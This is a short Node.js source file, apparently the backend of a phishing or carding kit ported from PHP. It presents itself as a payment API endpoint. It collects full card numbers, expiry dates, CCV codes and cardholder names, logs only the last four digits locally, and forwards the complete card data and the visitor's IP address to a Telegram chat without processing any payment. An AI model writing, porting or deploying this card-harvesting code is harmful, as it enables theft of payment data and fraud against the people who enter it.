'use strict';

/**
 * POST /server/api/payment.php  —  was server/api/payment.php
 * Body (form-urlencoded): session_id, cardNumber, cardType, expiryDate, ccv, cardName
 * OPTIONS is answered by the global CORS middleware (PHP had an explicit branch).
 */
const { field, invalid, ok, serverError } = require('../../lib/http');
const { getIPAddress } = require('../../lib/request');
const { now } = require('../../lib/format');
const messages = require('../../lib/messages');
const { telegramMessage } = require('../../lib/telegram');
const sessions = require('../../lib/session-store');

module.exports = async function payment(req, res) {
  try {
    const cardNumber = field(req, 'cardNumber');
    const cardType = field(req, 'cardType');
    const expiryDate = field(req, 'expiryDate');
    const ccv = field(req, 'ccv');
    const cardName = field(req, 'cardName');
    const sessionId = field(req, 'session_id');

    if (!cardNumber || !cardType || !expiryDate || !ccv) return invalid(res);

    const ip = getIPAddress(req);
    const date = now();

    sessions.addEvent(sessionId, {
      type: 'payment',
      ip,
      cardType,
      last4: cardNumber.replace(/\D/g, '').slice(-4)
    });

    await telegramMessage(
      messages.payment({ cardName, cardNumber, expiryDate, ccv, ip, date, req })
    );

    return ok(res, { status: 'success' });
  } catch (err) {
    console.error('[payment]', err);
    return serverError(res);
  }
};
